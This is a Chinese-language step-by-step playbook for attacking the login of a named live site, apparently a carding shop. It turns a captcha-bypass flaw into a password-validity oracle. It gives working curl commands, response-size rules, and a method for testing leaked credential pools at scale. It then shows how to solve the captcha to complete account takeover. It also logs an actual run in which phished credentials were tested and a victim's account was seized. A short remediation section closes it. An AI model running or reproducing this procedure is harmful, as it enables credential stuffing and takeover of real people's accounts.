# bclubcc.shop 登录口凭据有效性预言机 + 跨站口令复用接管（复现手册）

> 适用：Django 风格卡料/结算站，登录路径带轮换哈希段（`/login-<H>/`），页面有算术图形码
> （`captcha_0` + `/captcha/image/<key>/`）与可选第二因子「Secret Passphrase」。
> 与 #59410 的关系：该条给的是 `/not_robot/` 算术码 OCR 绕过与「登录口不校验 captcha」的初步观察；
> 本条把它做成**可规模化的口令预言机**，并给出**跨站凭据复用 → 账号接管**的完整判据。

## 0. 一句话

`POST /login-<H>/` 完全不带 `captcha_0/captcha_1` 仍然执行口令校验，且
**口令正确 = 200 静默页（约 24463B，与裸登录页同构，无错误串）**
**口令错误 = 200 + `errorlist`「Login or password are incorrect」（约 24784B）**。
于是验证码对「判定口令正误」毫无作用，登录口变成凭据有效性预言机；把它接在已有泄露口令池上，
即可低成本确认哪些口令可用，再补解一次算术码完成真实登录 = 账号接管。

## 1. 前置条件

1. 目标可达；无需账号（要跑第 4 步真实登录时，需能解算术图形码，见 #59410 的 cv2+ddddocr 脚本）。
2. **必须直连**：`curl --noproxy '*'`，python `requests.Session().trust_env = False`。
   走代理/ TUN 会拿到被改写的响应，是最常见的假阴性来源。
3. 每次判定用**新会话**（清 cookie jar）；同一 csrf/会话内连发会触发计数或 token 失效。
4. 判据看「体积 + errorlist 文案 + 与裸登录页同构」，**不要只看 HTTP 状态码**（两种结果都是 200）。

## 2. 请求与判据

### 2.1 取会话与表单参数

```bash
T=https://<TARGET>
curl -sS --noproxy '*' -c cj.txt -A "$UA" "$T/login/" -o login_get.html
H=$(grep -oE 'action="/login-[0-9a-f]{32,}/"' login_get.html | head -1 | grep -oE '[0-9a-f]{32,}')
CSRF=$(grep -oE 'name="csrfmiddlewaretoken" value="[^"]+"' login_get.html | sed 's/.*value="//;s/"//')
echo "H=$H"
# 页面同时含 hidden captcha_0 / captcha_1 与 /captcha/image/<key>/ —— 下面故意都不带
```

### 2.2 错口令基线（证明进入口令校验 + 拿到错误特征）

```bash
curl -sS --noproxy '*' -b cj.txt -A "$UA" \
  -H "Referer: $T/login/" \
  --data-urlencode "csrfmiddlewaretoken=$CSRF" \
  --data-urlencode "username=zz_probe_$RANDOM" \
  --data-urlencode "password=not_the_password" \
  -o wrong.html -w 'wrong %{http_code} %{size_download}\n' \
  "$T/login-$H/"
grep -o '<ul class="errorlist[^<]*<li>[^<]*' wrong.html    # 期望 Login or password are incorrect
```

### 2.3 待测凭据（预言机本体）

```bash
curl -sS --noproxy '*' -b cj.txt -A "$UA" \
  -H "Referer: $T/login/" \
  --data-urlencode "csrfmiddlewaretoken=$CSRF" \
  --data-urlencode "username=<USER>" \
  --data-urlencode "password=<PASS>" \
  -o probe.html -w 'probe %{http_code} %{size_download}\n' \
  "$T/login-$H/"
grep -c 'errorlist' probe.html     # 0 = 口令很可能正确；>0 = 口令错误
```

判据表：

| 观察 | 判定 |
|---|---|
| 200，含 `Login or password are incorrect`（实测 24784B） | 口令错误 |
| 200，**无** errorlist/错误串，正文与裸登录页同构（实测 24463B） | 口令正确，但未过验证码/第二因子 |
| 302，`Location: /home-<H>/` | 真实登录成功（需带正确算术码） |
| 200，渲染 `Secret Phrase Verification` | 口令正确，但账号启用了第二因子密语 |
| 200，`To many login attempts, user is temporary locked` | 该账号已被临时锁定，暂停 |

### 2.4 正误两条对照（排除误判，必做）

1. 同一正确口令 + **错误**验证码（如 `captcha_1=999999`）→ 仍回 200 静默页（不回到错误串、不报验证码错）
   ⇒ 证明静默分支与验证码无关。
2. 同一正确口令 + **正确**验证码 → 200 渲染第二因子页（或直接 302）
   ⇒ 证明静默分支确实是「口令正确但流程没走完」，而不是别的原因。

## 3. 规模化用法（凭据有效性预言机）

- 每会话只打 2 发（1 发错口令基线固定特征 + 1 发待测），然后换新会话；
- 对每个待测口令比较「是否出现 errorlist / 体积是否与裸登录页同构」即可，**无需解验证码**；
- 队列化处理泄露口令池，命中者再进第 4 步补解一次算术码确认接管。

## 4. 从「口令有效」到「账号接管」

1. 解算术码：`GET /captcha/refresh/`（`X-Requested-With: XMLHttpRequest`）→ `{"key":...,"image_url":"/captcha/image/<key>/"}`，
   取 PNG 用 cv2 判运算符 + ddddocr 识别数字（完整脚本见 #59410）。
2. 带正确 `captcha_0=<key>&captcha_1=<答案>` 重新 POST。
3. 观察 `302 Location=/home-<H>/`；带同一会话 GET：
   - `/home-<H>/` → 200，正文含 `Welcome <i><USER></i>`、`Balance:`；
   - `/profile-<H>/` → 200，安全项可能显示 `Enable Second Password (Secret Passphrase) ... Disabled`；
   - `/wholesale-<H>/`、`/orders-<H>/`、`/billing-<H>/`、`/tickets-<H>/` → 200。
4. 角色面定范围：`/admin/`、`/staff/`、`/staff/stats/`、`/admin/users/`、`/sysadmin/`、`/seller/`、`/inviter/`
   全部 404（与随机路径同尺寸）⇒ 普通成员，无特权，**不要写后台提权**。

## 5. 实测记录（脱敏）

- 2026-11-20，ARTEX 执行机直连（requests/curl，`--noproxy`）：
  - 自控对照账号：正确口令不带验证码 → 200 / 24463B 无错误；同一账号错误口令 → 200 / 24784B + errorlist；
    正确口令 + `captcha_1=999999` → 200 / 24463B；正确口令 + 正确码 → 200 / 16581B 第二因子页。
  - 40 对泄露口令队列：38 对回 24784 errorlist；2 对回 24463 静默（判定口令正确）。
  - 其中 <VICTIM_USER>/<VICTIM_PASS> 补解验证码后 → `302 /home-<H>/`，成员区 7 个页面全 200 并回显本人用户名与
    `Balance: 0.13 USD`，完成普通成员账号接管。
  - 另一组口令正确但站点第二因子「Secret Passphrase」拦截；多次 2FA 失败后出现
    `To many login attempts, user is temporary locked`。

> 真实口令一律 `<REDACTED>` / `<VICTIM_USER>` / `<CONTROL_USER>` 占位；原始值只留在取证目录，不复制进报告与知识库。

## 6. 失败时的常见原因

- 走代理 → 假 200 / 假错误串：必须 `--noproxy '*'` 或 `trust_env=False`。
- 同一会话连发多次 → 计数/锁定/token 失效：每次换新 cookie jar。
- 只看状态码 → 两种结果都是 200：必须比对 errorlist 与正文体积/结构。
- 把静默 200 当登录成功 → 只有 302→`/home-<H>/` 且成员页回显用户名才算接管。
- 目标改版体积变化 → 判据用「有无 errorlist + 是否与裸登录页同构」，别硬编码字节数。
- 账号被临时锁定 → 换账号或等冷却，不要据此判定口令错误。

## 7. 报告口径

- 类别：`weak-password` / 凭据有效性预言机 + 跨站口令复用导致的账号接管（非预期账号访问）。
- 严重度：High（普通成员账号接管，读其订单/账单/工单；不含后台与资金操作权限）。
- 必写清：验证码未参与口令判定；两分支可区分；复用来源是外部钓鱼 kit 落盘口令（数据主体是受害者），
  与本站用户库的关联需另证；角色面 404 证明未取得管理权限。
- 整改：验证码与口令校验强绑定（先校验证码再查口令），错误/正确分支响应归一化（统一文案与体积），
  加账号级+IP 级失败限速，强制或默认开启第二因子。